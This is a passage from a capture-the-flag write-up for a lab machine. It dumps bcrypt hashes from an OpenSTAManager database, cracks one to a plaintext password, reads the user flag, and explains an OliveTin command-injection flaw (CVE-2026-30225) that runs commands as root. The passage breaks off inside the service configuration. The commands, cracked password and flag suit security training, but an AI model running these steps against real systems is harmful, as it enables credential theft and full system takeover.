tcp   LISTEN 0      4096         0.0.0.0:33437      0.0.0.0:*                                                           
tcp   LISTEN 0      100        127.0.0.1:25         0.0.0.0:*                                                           
tcp   LISTEN 0      100          0.0.0.0:993        0.0.0.0:*                                                           
tcp   LISTEN 0      100          0.0.0.0:995        0.0.0.0:*                                                           
tcp   LISTEN 0      4096            [::]:38039         [::]:*                                                           
tcp   LISTEN 0      4096            [::]:60629         [::]:*                                                           
tcp   LISTEN 0      4096            [::]:56377         [::]:*                                                           
tcp   LISTEN 0      4096            [::]:40443         [::]:*                                                           
tcp   LISTEN 0      100            [::1]:25            [::]:*                                                           
tcp   LISTEN 0      64              [::]:38867         [::]:*                                                           
tcp   LISTEN 0      100             [::]:143           [::]:*                                                           
tcp   LISTEN 0      64              [::]:2049          [::]:*                                                           
tcp   LISTEN 0      4096            [::]:22            [::]:*                                                           
tcp   LISTEN 0      4096            [::]:111           [::]:*                                                           
tcp   LISTEN 0      100             [::]:110           [::]:*                                                           
tcp   LISTEN 0      511             [::]:80            [::]:*    users:(("nginx",pid=1545,fd=6),("nginx",pid=1544,fd=6))
tcp   LISTEN 0      100             [::]:993           [::]:*                                                           
tcp   LISTEN 0      100             [::]:995           [::]:*
```

Filesystem enumeration under `/opt` revealed an `OliveTin` installation. OliveTin provides a web interface and API for executing predefined administrative actions, so its presence became a potential privilege escalation lead—especially if the service ran with elevated privileges.

```shell
www-data@enigma:~/html/openstamanager/files$ ls -la /opt
total 16
drwxr-xr-x  3 root root 4096 Jun 23 14:14 .
drwxr-xr-x 23 root root 4096 Jun 23 14:14 ..
drwxr-xr-x  3 root root 4096 Jun 23 14:14 OliveTin
-rw-r--r--  1 root root  436 May 26 10:51 roundcube
```

## MySQL Database Enumeration

The credentials from `config.inc.php` were used to connect to the local database. Because the listener was bound to `127.0.0.1`, the connection had to originate from the compromised host rather than directly from the attack machine.

```shell
www-data@enigma:~/html/openstamanager$ mysql -u brollin -p
Enter password: 
Welcome to the MySQL monitor.  Commands end with ; or \g.
Your MySQL connection id is 1199
Server version: 8.0.46-0ubuntu0.24.04.3 (Ubuntu)

Copyright (c) 2000, 2026, Oracle and/or its affiliates.

Oracle is a registered trademark of Oracle Corporation and/or its
affiliates. Other names may be trademarks of their respective
owners.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

mysql>
```

After successful authentication, the available databases were enumerated to identify the schema associated with the compromised application.

```shell
mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| openstamanager     |
| performance_schema |
+--------------------+
3 rows in set (0.01 sec)
```

The `openstamanager` database matched the deployed application and was selected for further inspection.

```shell
mysql> use openstamanager;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
```

The schema contained more than two hundred tables. Rather than reviewing them individually, attention shifted towards names associated with users, authentication and internal application metadata. The `zz_users` table was the most direct candidate.

```shell
mysql> show tables;
+---------------------------------+
| Tables_in_openstamanager        |
+---------------------------------+
| an_anagrafiche                  |
| an_anagrafiche_agenti           |
| an_assicurazione_crediti        |
| an_mansioni                     |
| an_nazioni                      |
| an_nazioni_lang                 |
| an_pagamenti_anagrafiche        |
| an_provenienze                  |
| an_provenienze_lang             |
| an_referenti                    |
| an_regioni                      |
| an_regioni_lang                 |
| an_relazioni                    |
| an_relazioni_lang               |
| an_sdi                          |
| an_sedi                         |
| an_sedi_tecnici                 |
| an_settori                      |
| an_settori_lang                 |
| an_tipianagrafiche              |
| an_tipianagrafiche_anagrafiche  |
| an_tipianagrafiche_lang         |
| an_zone                         |
| co_banche                       |
| co_categorie_contratti          |
| co_categorie_contratti_lang     |
| co_contratti                    |
| co_contratti_tipiintervento     |
| co_dichiarazioni_intento        |
| co_documenti                    |
| co_fatturazione_contratti       |
| co_iva                          |
| co_iva_lang                     |
| co_mandati_sepa                 |
| co_movimenti                    |
| co_movimenti_modelli            |
| co_pagamenti                    |
| co_pagamenti_lang               |
| co_pianodeiconti1               |
| co_pianodeiconti2               |
| co_pianodeiconti3               |
| co_preventivi                   |
| co_promemoria                   |
| co_provvigioni                  |
| co_riferimenti_righe            |
| co_righe_ammortamenti           |
| co_righe_contratti              |
| co_righe_documenti              |
| co_righe_preventivi             |
| co_righe_promemoria             |
| co_ritenuta_contributi          |
| co_ritenutaacconto              |
| co_rivalse                      |
| co_scadenziario                 |
| co_stampecontabili              |
| co_staticontratti               |
| co_staticontratti_lang          |
| co_statidocumento               |
| co_statidocumento_lang          |
| co_statipreventivi              |
| co_statipreventivi_lang         |
| co_tipi_scadenze                |
| co_tipi_scadenze_lang           |
| co_tipidocumento                |
| co_tipidocumento_lang           |
| do_categorie                    |
| do_categorie_lang               |
| do_documenti                    |
| do_permessi                     |
| dt_aspettobeni                  |
| dt_aspettobeni_lang             |
| dt_causalet                     |
| dt_causalet_lang                |
| dt_ddt                          |
| dt_porto                        |
| dt_porto_lang                   |
| dt_righe_ddt                    |
| dt_spedizione                   |
| dt_spedizione_lang              |
| dt_statiddt                     |
| dt_statiddt_lang                |
| dt_tipiddt                      |
| dt_tipiddt_lang                 |
| em_accounts                     |
| em_email_attachment             |
| em_email_print                  |
| em_email_receiver               |
| em_email_upload                 |
| em_emails                       |
| em_files_categories_template    |
| em_list_receiver                |
| em_lists                        |
| em_lists_lang                   |
| em_mansioni_template            |
| em_newsletter_receiver          |
| em_newsletters                  |
| em_print_template               |
| em_templates                    |
| em_templates_lang               |
| fe_causali_pagamento_ritenuta   |
| fe_modalita_pagamento           |
| fe_modalita_pagamento_lang      |
| fe_natura                       |
| fe_natura_lang                  |
| fe_regime_fiscale               |
| fe_regime_fiscale_lang          |
| fe_stati_documento              |
| fe_stati_documento_lang         |
| fe_tipi_documento               |
| fe_tipi_documento_lang          |
| fe_tipi_ritenuta                |
| fe_tipo_cassa                   |
| in_fasceorarie                  |
| in_fasceorarie_lang             |
| in_fasceorarie_tipiintervento   |
| in_interventi                   |
| in_interventi_tags              |
| in_interventi_tecnici           |
| in_interventi_tecnici_assegnati |
| in_righe_interventi             |
| in_righe_tipiinterventi         |
| in_statiintervento              |
| in_statiintervento_lang         |
| in_tags                         |
| in_tariffe                      |
| in_tipiintervento               |
| in_tipiintervento_lang          |
| mg_articoli                     |
| mg_articoli_barcode             |
| mg_articoli_lang                |
| mg_articolo_attributo           |
| mg_attributi                    |
| mg_attributi_lang               |
| mg_attributo_combinazione       |
| mg_causali_movimenti            |
| mg_causali_movimenti_lang       |
| mg_combinazioni                 |
| mg_combinazioni_lang            |
| mg_fornitore_articolo           |
| mg_listini                      |
| mg_listini_articoli             |
| mg_movimenti                    |
| mg_piani_sconto                 |
| mg_prezzi_articoli              |
| mg_prodotti                     |
| mg_scorte_sedi                  |
| mg_unitamisura                  |
| mg_valori_attributi             |
| my_componenti                   |
| my_componenti_interventi        |
| my_impianti                     |
| my_impianti_contratti           |
| my_impianti_interventi          |
| my_impianto_componenti          |
| or_ordini                       |
| or_righe_ordini                 |
| or_statiordine                  |
| or_statiordine_lang             |
| or_tipiordine                   |
| or_tipiordine_lang              |
| updates                         |
| zz_api_log                      |
| zz_api_resources                |
| zz_cache                        |
| zz_cache_lang                   |
| zz_categorie                    |
| zz_categorie_lang               |
| zz_check_user                   |
| zz_checklist_items              |
| zz_checklists                   |
| zz_checks                       |
| zz_currencies                   |
| zz_currencies_lang              |
| zz_default_description          |
| zz_default_description_module   |
| zz_events                       |
| zz_field_record                 |
| zz_fields                       |
| zz_files                        |
| zz_files_categories             |
| zz_files_print                  |
| zz_group_module                 |
| zz_group_module_lang            |
| zz_group_segment                |
| zz_group_view                   |
| zz_groups                       |
| zz_groups_lang                  |
| zz_hooks                        |
| zz_hooks_lang                   |
| zz_imports                      |
| zz_imports_lang                 |
| zz_langs                        |
| zz_logs                         |
| zz_marche                       |
| zz_modules                      |
| zz_modules_lang                 |
| zz_notes                        |
| zz_oauth2                       |
| zz_operations                   |
| zz_otp_tokens                   |
| zz_permissions                  |
| zz_plugins                      |
| zz_plugins_lang                 |
| zz_prints                       |
| zz_prints_lang                  |
| zz_segments                     |
| zz_segments_lang                |
| zz_semaphores                   |
| zz_settings                     |
| zz_settings_lang                |
| zz_storage_adapters             |
| zz_tasks                        |
| zz_tasks_lang                   |
| zz_tasks_logs                   |
| zz_tokens                       |
| zz_user_sedi                    |
| zz_users                        |
| zz_views                        |
| zz_views_lang                   |
| zz_widgets                      |
| zz_widgets_lang                 |
+---------------------------------+
221 rows in set (0.00 sec)
```

Querying `zz_users` returned two enabled application accounts and their password hashes. The record for `haris` was particularly significant because the same username had already been identified as the only non-root local account with an interactive shell. The `$2y$10$` prefix identified a PHP-compatible `bcrypt` hash with a cost factor of `10`, corresponding to `2^10` key expansion rounds per password candidate.

```shell
mysql> select * from zz_users \G;
*************************** 1. row ***************************
           id: 1
     username: admin
     password: $2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu
        email: admin@enigma.htb
 idanagrafica: 1
     idgruppo: 1
      enabled: 1
   created_at: 2026-02-18 19:26:52
   updated_at: 2026-02-18 19:26:52
  reset_token: NULL
image_file_id: NULL
      options: 
*************************** 2. row ***************************
           id: 2
     username: haris
     password: $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC
        email: haris@enigma.htb
 idanagrafica: 1
     idgruppo: 5
      enabled: 1
   created_at: 2026-02-18 20:58:28
   updated_at: 2026-05-26 11:07:03
  reset_token: NULL
image_file_id: NULL
      options: 
2 rows in set (0.01 sec)

ERROR: 
No query specified
```

## Privilege Escalation to haris

### Cracking bcrypt Hash using John the Ripper

The `bcrypt` hash belonging to `haris` was copied into a separate file for offline recovery. Although bcrypt is deliberately expensive to calculate and includes a per-password salt, it cannot compensate for a weak password that already appears in a common dictionary.

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Enigma/files]
└─$ cat haris.hash 
$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC
```

`John the Ripper` automatically recognized the bcrypt format and tested candidates from `rockyou.txt`. The password was recovered within a few seconds, demonstrating that the selected secret was too weak despite the use of a modern password hashing algorithm.

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Enigma/files]
└─$ sudo john haris.hash --wordlist=/usr/share/wordlists/rockyou.txt 
[sudo] password for kali: 
Using default input encoding: UTF-8
Loaded 1 password hash (bcrypt [Blowfish 32/64 X3])
Cost 1 (iteration count) is 1024 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
bestfriends      (?)     
1g 0:00:00:05 DONE (2026-06-27 21:57) 0.1956g/s 133.8p/s 133.8c/s 133.8C/s gloria..010203
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```

The recovered plaintext password was recorded for authentication as the local user.

| Password    |
| ----------- |
| bestfriends |

Using `su` with the recovered password successfully changed the current security context from the restricted web server account to `haris`. This was also the only option to switch to `haris` since SSH authentication was not allowed.

```shell
www-data@enigma:~/html/openstamanager$ su haris
Password: 
haris@enigma:/var/www/html/openstamanager$
```

## user.txt

With access to the local user established, the user flag could be retrieved from the home directory.

```shell
haris@enigma:~$ cat user.txt 
41cff643bcbd452a97969a48b1bc8dea
```

## Enumeration (haris)

Enumeration continued from the new account by checking its identity and group memberships. The account did not belong to an obviously privileged group, so the previously discovered OliveTin service remained the strongest lead.

```shell
haris@enigma:~$ id
uid=1000(haris) gid=1000(haris) groups=1000(haris),100(users)
```

The OliveTin installation directory contained the application binary, documentation, web assets and an example configuration. The files were readable but not writable by `haris`, ruling out a straightforward binary or configuration replacement attack.

```shell
haris@enigma:/opt/OliveTin/OliveTin-linux-amd64$ ls -la
total 14644
drwxr-xr-x  4 root  root      4096 Jun 23 14:14 .
drwxr-xr-x  3 root  root      4096 Jun 23 14:14 ..
-rw-r--r--  1 kevin kevin    13681 Feb 14 20:41 config.yaml
-rw-r--r--  1 kevin kevin     1307 Feb 14 20:41 Dockerfile
-rw-r--r--  1 kevin kevin    34523 Feb 14 20:41 LICENSE
-rwxr-xr-x  1 kevin kevin 14905528 Feb 14 20:46 OliveTin
-rw-r--r--  1 kevin kevin     5249 Feb 14 20:41 README.md
drwxr-xr-x 10 root  root      4096 Jun 23 14:14 var
drwxr-xr-x  3 root  root      4096 Jun 23 14:14 webui
```

Reviewing the bundled configuration clarified how OliveTin represented actions and interpolated user-supplied arguments into shell commands. It also showed that the product exposed an HTTP frontend and API on port `1337`, matching the localhost listener observed earlier.

```shell
haris@enigma:/opt/OliveTin/OliveTin-linux-amd64$ cat config.yaml 
# There is a built-in micro proxy that will host the webui and REST API all on
# one port (this is called the "Single HTTP Frontend") and means you just need
# one open port in the container/firewalls/etc.
#
# Listen on all addresses available, port 1337
listenAddressSingleHTTPFrontend: 0.0.0.0:1337

# Choose from INFO (default), WARN and DEBUG
# Docs: https://docs.olivetin.app/advanced_configuration/logs.html 
logLevel: "INFO"

# Actions are commands that are executed by OliveTin, and normally show up as
# buttons on the WebUI.
#
# Docs: https://docs.olivetin.app/action_execution/create_your_first.html
actions:
  # This is the most simple action, it just runs the command and flashes the
  # button to indicate status.
  #
  # If you are running OliveTin in a container remember to pass through the
  # docker socket! https://docs.olivetin.app/solutions/container-control-panel/index.html
  - title: Ping the Internet
    shell: ping -c 3 1.1.1.1
    icon: ping
    popupOnStart: execution-dialog-stdout-only

  # This uses `popupOnStart: execution-dialog-stdout-only` to simply show just
  # the command output.
  - title: Check disk space
    icon: disk
    shell: df -h /media
    popupOnStart: execution-dialog-stdout-only

  # This uses `popupOnStart: execution-dialog` to show a dialog with more
  # information about the command that was run.
  - title: check dmesg logs
    shell: dmesg | tail
    icon: logs
    popupOnStart: execution-dialog

  # This uses `popupOnStart: execution-button` to display a mini button that
  # links to the logs.
  #
  # You can also rate-limit actions too.
  - title: date
    shell: date
    id: date
    timeout: 6
    icon: clock
    popupOnStart: execution-button
    maxRate:
      - limit: 3
        duration: 1m

  # You are not limited to operating system commands, and of course you can run
  # your own scripts. Here `maxConcurrent` stops the script running multiple
  # times in parallel. There is also a timeout that will kill the command if it
  # runs for too long.
  - title: Run backup script
    shell: /opt/backupScript.sh
    shellAfterCompleted: "apprise -t 'Notification: Backup script completed' -b 'The backup script completed with code {{ exitCode}}. The log is: \n {{ output }} '"
    maxConcurrent: 1
    timeout: 10
    icon: backup
    popupOnStart: execution-dialog

  # When you want to prompt users for input, that is when you should use
  # `arguments` - this presents a popup dialog and asks for argument values.
  #
  # Docs: https://docs.olivetin.app/action_examples/ping.html
  - title: Ping host
    id: ping_host
    shell: ping {{ host }} -c {{ count }}
    icon: ping
    timeout: 100
    popupOnStart: execution-dialog-stdout-only
    arguments:
      - name: host
        title: Host
        type: ascii_identifier
        default: example.com
        description: The host that you want to ping

      - name: count
        title: Count
        type: int
        default: 3
        description: How many times to do you want to ping?

  # OliveTin can control containers - docker is just a command line app.
  #
  # However, if you are running in a container you will need to do some setup,
  # see the docs below.
  #
  # Docs: https://docs.olivetin.app/solutions/container-control-panel/index.html
  - title: Restart Docker Container
    icon: restart
    shell: docker restart {{ .CurrentEntity }}
    arguments:
      - name: container
        title: Container name
        choices:
          - value: plex
          - value: traefik
          - value: grafana

  # There is a special `confirmation` argument to help against accidental clicks
  # on "dangerous" actions.
  #
  # Docs: https://docs.olivetin.app/args/input_confirmation.html
  - title: Delete old backups
    icon: ashtonished
    shell: rm -rf /opt/oldBackups/
    arguments:
      - type: html
        title: Description
        default:
          The documentation for this action can be found at <a href = "example.com">example.com</a>.
      - type: confirmation
        title: Are you sure?!

  # This is an action that runs a script included with OliveTin, that will
  # download themes. You will still need to set theme "themeName" in your config.
  #
  # Docs: https://docs.olivetin.app/reference/reference_themes_for_users.html
  - title: Get OliveTin Theme
    exec: 
      - "olivetin-get-theme"
      - "{{ themeGitRepo }}"
      - "{{ themeFolderName }}"
    icon: theme
    arguments:
      - name: themeGitRepo
        title: Theme's Git Repository
        description: Find new themes at https://olivetin.app/themes
        type: url

      - name: themeFolderName
        title: Theme's Folder Name
        type: ascii_identifier

  # Sometimes you want to run actions on other servers - don't overcomplicate
  # it, just use SSH! OliveTin includes a helper to make this easier, which is
  # entirely optional. You can also setup SSH manually.
  #
  # Docs: https://docs.olivetin.app/action_examples/ssh-easy.html
  # Docs: https://docs.olivetin.app/action_examples/ssh-manual.html
  - title: "Setup easy SSH"
    icon: ssh
    shell: olivetin-setup-easy-ssh
    popupOnStart: execution-dialog

  # Here's how to use SSH with the "easy" config, to restart a service on
  # another server.
  #
  # Docs: https://docs.olivetin.app/action_examples/ssh-easy.html
  # Docs: https://docs.olivetin.app/action_examples/systemd_service.html
  - title: Restart httpd on server1
    id: restart_httpd
    icon: restart
    timeout: 1
    shell: ssh -F /config/ssh/easy.cfg root@server1 'service httpd restart'

  # Lots of people use OliveTin to build web interfaces for their electronics
  # projects. It's best to install OliveTin as a native package (eg, .deb), and
  # then you can use either a python script or the `gpio` command.
  - title: Toggle GPIO light
    shell: gpioset gpiochip1 9=1
    icon: light

  # There are several built-in shortcuts for the `icon` option, but you
  # can also just specify any HTML, this includes any unicode character,
  # or a <img = "..." /> link to a custom icon.
  #
  # Docs: https://docs.olivetin.app/action_customization/icons.html
  #
  # Lots of people use OliveTin to easily execute ansible-playbooks. You
  # probably want a much longer timeout as well (so that ansible completes).
  #
  # Docs: https://docs.olivetin.app/action_examples/ansible.html
  - title: "Run Automation Playbook"
    icon: '&#129302;'
    shell: ansible-playbook -i /etc/hosts /root/myRepo/myPlaybook.yaml
    timeout: 120

  # The following actions are "dummy" actions, used in a Dashboard. As long as
  # you have these referenced in a dashboard, they will not show up in the
  # `actions` view.
  - title: Ping hypervisor1
    shell: echo "hypervisor1 online"

  - title: Ping hypervisor2
    shell: echo "hypervisor2 online"

  - title: Ping hypervisor3
    shell: echo "hypervisor3 online"

  - title: Ping hypervisor4
    shell: echo "hypervisor4 online"

  - title: "{{ server.name }} Wake on Lan"
    shell: echo "Sending Wake on LAN to {{ server.hostname }}"
    icon: <iconify-icon icon="carbon:awake"></iconify-icon>
    entity: server

  - title: "{{ server.name }} Power Off"
    shell: "echo 'Power Off Server: {{ server.hostname }}'"
    icon: <iconify-icon icon="carbon:flash-off"></iconify-icon>
    entity: server

  - title: "{{ server.name }} Print server name"
    shell: 'echo "Server name: {{ server.name }}"'
    entity: server

  - title: Ping All Servers
    shell: "echo 'Ping all servers'"
    icon: ping

  - title: Start {{ .CurrentEntity.Names }}
    icon: box
    shell: docker start {{ .CurrentEntity.Names }}
    entity: container
    triggers: ["Update container entity file"]

  - title: Stop {{ .CurrentEntity.Names }}
    icon: box
    shell: docker stop {{ .CurrentEntity.Names }}
    entity: container
    triggers: ["Update container entity file"]

  # Lastly, you can hide actions from the web UI, this is useful for creating
  # background helpers that execute only on startup or a cron, for updating
  # entity files.

  # - title: Update container entity file
  #   shell: 'docker ps -a --format json > /etc/OliveTin/entities/containers.json'
  #   hidden: true
  #   execOnStartup: true
  #   execOnCron: '*/1 * * * *'

# An entity is something that exists - a "thing", like a VM, or a Container
# is an entity. OliveTin allows you to then dynamically generate actions based
# around these entities.
#
# This is really useful if you want to generate wake on lan or poweroff actions
# for `server` entities, for example.
#
# A very popular use case that entities were designed for was for `container`
# entities - in a similar way you could generate `start`, `stop`, and `restart`
# container actions.
#
# Entities are just loaded fome files on disk, OliveTin will also watch these
# files for updates while OliveTin is running, and update entities.
#
# Entities can have properties defined in those files, and those can be used
# in your configuration as variables. For example; `container.status`,
# or `vm.hostname`.
#
# Docs: https://docs.olivetin.app/entities/intro.html
entities:
  # YAML files are the default expected format, so you can use .yml or .yaml,
  # or even .txt, as long as the file contains valid a valid yaml LIST, then it
  # will load properly.
  #
  # Docs: https://docs.olivetin.app/entities/intro.html
  - file: entities/servers.yaml
    name: server

  - file: entities/containers.json
    name: container

# Dashboards are a way of taking actions from the default "actions" view, and
# organizing them into groups - either into folders, or fieldsets.
#
# The only way to properly use entities, are to use them with a `fieldset` on
# a dashboard.
#
# Docs: https://docs.olivetin.app/dashboards/intro.html
dashboards:
  # Top level items are dashboards.
  - title: My Servers
    contents:
      - title: All Servers
        type: fieldset
        contents:
          # The contents of a dashboard will try to look for an action with a
          # matching title IF the `contents: ` property is empty.
          - title: Ping All Servers

          # If you create an item with some "contents:", OliveTin will show that as
          # directory.
          - title: Hypervisors
            contents:
              - title: Ping hypervisor1
              - title: Ping hypervisor2
              - title: More hypervisors
                type: directory
                contents:
                  - title: Ping hypervisor3
                  - title: Ping hypervisor4

      # If you specify `type: fieldset` and some `contents`, it will show your
      # actions grouped together without a folder.
      - type: fieldset
        entity: server
        title: 'Server: {{ .CurrentEntity.hostname }}'
        contents:
          # By default OliveTin will look for an action with a matching title
          # and put it on the dashboard.
          #
          # Fieldsets  also support `type: display`, which can display arbitary
          # text. This is useful for displaying things like a container's state.
          - type: display
            title: |
              Hostname: <strong>{{ server.name }}</strong>
              IP Address: <strong>{{ server.ip }}</strong>

          # These are the actions (defined above) that we want on the dashboard.
          - title: '{{ server.name }} Wake on Lan'
          - title: '{{ server.name }} Power Off'

          - title: More Options
            type: directory
            contents:
              - title: '{{ server.name }} Print server name'

  # This is the second dashboard.
  - title: My Containers
    contents:
      - title: 'Container {{ .CurrentEntity.Names }} ({{ .CurrentEntity.Image }})'
        entity: container
        type: fieldset
        contents:
          - type: display
            title: |
              {{ container.RunningFor }} <br /><br /><strong>{{ container.State }}</strong>

          - title: 'Start {{ .CurrentEntity.Names }}'
          - title: 'Stop {{ .CurrentEntity.Names }}'


# Security - Authentication

# This setting effectively enables or disables guests. 
# If set to "true", then users will have to login to do anything.
authRequireGuestsToLogin: false

# This form of auth is the simplest to setup - just define users and passwords
# in the config. OliveTin also supports header-based auth, OAuth2,
# and JWT authentication which are documented separately.
#
# Docs: https://docs.olivetin.app/security/local.html
# 
# How to get a hashed password:
# Docs: https://docs.olivetin.app/security/local.html#_get_a_argon2id_hashed_password
authLocalUsers:
  enabled: true
#  users:
#    - username: alice
#      usergroup: admins
#      password: "$argon2id$v=19$m=65536,t=4,p=2$puyxA0s555TSFx7hnFLCXA$PyhLGpZtvpMMvc2DgMWkM8OJMKO55euwV5gm//1iwx4"

# Security - Access Control

# Policies affect the whole app (eg: ability to view the log list).
# Docs: https://docs.olivetin.app/security/acl.html
defaultPolicy:
  showDiagnostics: true
  showLogList: true

# Permissions affect actions (eg: ability to view a specific log).
# Docs: https://docs.olivetin.app/security/acl.html
defaultPermissions:
  view: true
  exec: true
  logs: true

# OliveTin uses access control lists to match up policy and permissions to users.
# Docs: https://docs.olivetin.app/security/acl.html
accessControlLists:
  - name: admin_acl
    matchUsergroups: ["admins"]
    policy:
      showDiagnostics: true
    permissions:
      view: true
      exec: true
      logs: true

# OliveTin contains many more configuration options not in this default config.
# Check out docs.olivetin.app for a setting if you feel like you're missing something.
```

The execution context of the running service determined the impact of any command execution flaw. Process enumeration confirmed that OliveTin was running as `root`, meaning that commands launched through the service would inherit full system privileges.

```shell
haris@enigma:/opt/OliveTin/OliveTin-linux-amd64$ ps aux | grep -i '[o]livet'
root        1495  0.0  0.4 1239888 17984 ?       Ssl  19:01   0:00 /usr/local/bin/OliveTin
```

## Privilege Escalation to root

### CVE-2026-30225: OliveTin Local Privilege Escalation

With OliveTin confirmed as a root-owned service, the installed version was identified to determine whether it matched any publicly documented vulnerabilities. The binary reported version `3000.10.0`.

```shell
haris@enigma:/opt/OliveTin/OliveTin-linux-amd64$ ./OliveTin --version 2>/dev/null || strings ./OliveTin | grep -iE "version|3000"
```

```shell
<--- CUT FOR BREVITY --->
currentVersion
3000.10.0
build   -ldflags="-s -w -X main.version=3000.10.0 -X main.commit=d22bdeb -X main.date=2026-02-14T20:41:10Z"
runtime.vdsoFindVersion
<--- CUT FOR BREVITY --->
```

Research into this release identified `CVE-2026-30225`, a local privilege escalation caused by unsafe interpolation of action arguments into shell commands. The flaw becomes critical when an unprivileged user can invoke an action containing attacker-controlled values and the OliveTin daemon itself runs with elevated privileges.

- [https://github.com/OliveTin/OliveTin/security/advisories/GHSA-p443-p7w5-2f7f](https://github.com/OliveTin/OliveTin/security/advisories/GHSA-p443-p7w5-2f7f)

The example configuration under `/opt` was not necessarily the file used by the active service. We therefore inspected `/etc/OliveTin`, the conventional system-wide configuration location, and found the root-owned production configuration.

```shell
haris@enigma:/opt/OliveTin/OliveTin-linux-amd64$ ls -la /etc/OliveTin
total 36
drwxr-xr-x   3 root root  4096 Jun 23 14:14 .
drwxr-xr-x 132 root root 12288 Jun 23 14:14 ..
-rw-r--r--   1 root root 14158 Mar  4 10:32 config.yaml
drwxr-xr-x   3 root root  4096 Jun 23 14:14 custom-webui
```

The active configuration exposed the service only on `127.0.0.1:1337`, but that restriction was no longer relevant from a local shell. More importantly, the `Backup Database` action constructed a command by inserting three arguments directly into a shell string:

`mysqldump -u {{ db_user }} -p'{{ db_pass }}' {{ db_name }} > /opt/backups/backup.sql`

The `db_pass` value was enclosed in single quotes but was not safely escaped before reaching the shell. A supplied single quote could therefore close the intended password argument, a semicolon could terminate the `mysqldump` command and a hash character could comment out the remaining template. The same configuration also disabled mandatory guest authentication and granted execution permission through the default policy, allowing the action to be invoked as the unauthenticated `guest` identity through the local API.

```shell
haris@enigma:/opt/OliveTin/OliveTin-linux-amd64$ cat /etc/OliveTin/config.yaml
# There is a built-in micro proxy that will host the webui and REST API all on
# one port (this is called the "Single HTTP Frontend") and means you just need
# one open port in the container/firewalls/etc.
#
# Listen on all addresses available, port 1337
listenAddressSingleHTTPFrontend: 127.0.0.1:1337

# Choose from INFO (default), WARN and DEBUG
# Docs: https://docs.olivetin.app/advanced_configuration/logs.html 
logLevel: "INFO"

# Actions are commands that are executed by OliveTin, and normally show up as
# buttons on the WebUI.
#
# Docs: https://docs.olivetin.app/action_execution/create_your_first.html
actions:
  # This is the most simple action, it just runs the command and flashes the
  # button to indicate status.
  #
  # If you are running OliveTin in a container remember to pass through the
  # docker socket! https://docs.olivetin.app/solutions/container-control-panel/index.html
  - title: Ping the Internet
    shell: ping -c 3 1.1.1.1
    icon: ping
    popupOnStart: execution-dialog-stdout-only

  # This uses `popupOnStart: execution-dialog-stdout-only` to simply show just
  # the command output.
  - title: Check disk space
    icon: disk
    shell: df -h /media
    popupOnStart: execution-dialog-stdout-only

  # This uses `popupOnStart: execution-dialog` to show a dialog with more
  # information about the command that was run.
  - title: check dmesg logs
    shell: dmesg | tail
    icon: logs
    popupOnStart: execution-dialog

  # This uses `popupOnStart: execution-button` to display a mini button that
  # links to the logs.
  #
  # You can also rate-limit actions too.
  - title: date
    shell: date
    id: date
    timeout: 6
    icon: clock
    popupOnStart: execution-button
    maxRate:
      - limit: 3
        duration: 1m

  # You are not limited to operating system commands, and of course you can run
  # your own scripts. Here `maxConcurrent` stops the script running multiple
  # times in parallel. There is also a timeout that will kill the command if it
  # runs for too long.
  - title: Run backup script
    shell: /opt/backupScript.sh
    shellAfterCompleted: "apprise -t 'Notification: Backup script completed' -b 'The backup script completed with code {{ exitCode}}. The log is: \n {{ output }} '"
    maxConcurrent: 1
    timeout: 10
    icon: backup
    popupOnStart: execution-dialog

  # When you want to prompt users for input, that is when you should use
  # `arguments` - this presents a popup dialog and asks for argument values.
  #
  # Docs: https://docs.olivetin.app/action_examples/ping.html
  - title: Ping host
    id: ping_host
    shell: ping {{ host }} -c {{ count }}
    icon: ping
    timeout: 100
    popupOnStart: execution-dialog-stdout-only
    arguments:
      - name: host
        title: Host
        type: ascii_identifier
        default: example.com
        description: The host that you want to ping

      - name: count
        title: Count
        type: int
        default: 3
        description: How many times to do you want to ping?

  # OliveTin can control containers - docker is just a command line app.
  #
  # However, if you are running in a container you will need to do some setup,
  # see the docs below.
  #
  # Docs: https://docs.olivetin.app/solutions/container-control-panel/index.html
  - title: Restart Docker Container
    icon: restart
    shell: docker restart {{ .CurrentEntity }}
    arguments:
      - name: container
        title: Container name
        choices:
          - value: plex
          - value: traefik
          - value: grafana

  # There is a special `confirmation` argument to help against accidental clicks
  # on "dangerous" actions.
  #
  # Docs: https://docs.olivetin.app/args/input_confirmation.html
  - title: Delete old backups
    icon: ashtonished
    shell: rm -rf /opt/oldBackups/
    arguments:
      - type: html
        title: Description
        default:
          The documentation for this action can be found at <a href = "example.com">example.com</a>.
      - type: confirmation
        title: Are you sure?!

  # This is an action that runs a script included with OliveTin, that will
  # download themes. You will still need to set theme "themeName" in your config.
  #
  # Docs: https://docs.olivetin.app/reference/reference_themes_for_users.html
  - title: Get OliveTin Theme
    exec: 
      - "olivetin-get-theme"
      - "{{ themeGitRepo }}"
      - "{{ themeFolderName }}"
    icon: theme
    arguments:
      - name: themeGitRepo
        title: Theme's Git Repository
        description: Find new themes at https://olivetin.app/themes
        type: url

      - name: themeFolderName
        title: Theme's Folder Name
        type: ascii_identifier

  # Sometimes you want to run actions on other servers - don't overcomplicate
  # it, just use SSH! OliveTin includes a helper to make this easier, which is
  # entirely optional. You can also setup SSH manually.
  #
  # Docs: https://docs.olivetin.app/action_examples/ssh-easy.html
  # Docs: https://docs.olivetin.app/action_examples/ssh-manual.html
  - title: "Setup easy SSH"
    icon: ssh
    shell: olivetin-setup-easy-ssh
    popupOnStart: execution-dialog

  # Here's how to use SSH with the "easy" config, to restart a service on
  # another server.
  #
  # Docs: https://docs.olivetin.app/action_examples/ssh-easy.html
  # Docs: https://docs.olivetin.app/action_examples/systemd_service.html
  - title: Restart httpd on server1
    id: restart_httpd
    icon: restart
    timeout: 1
    shell: ssh -F /config/ssh/easy.cfg root@server1 'service httpd restart'

  # Lots of people use OliveTin to build web interfaces for their electronics
  # projects. It's best to install OliveTin as a native package (eg, .deb), and
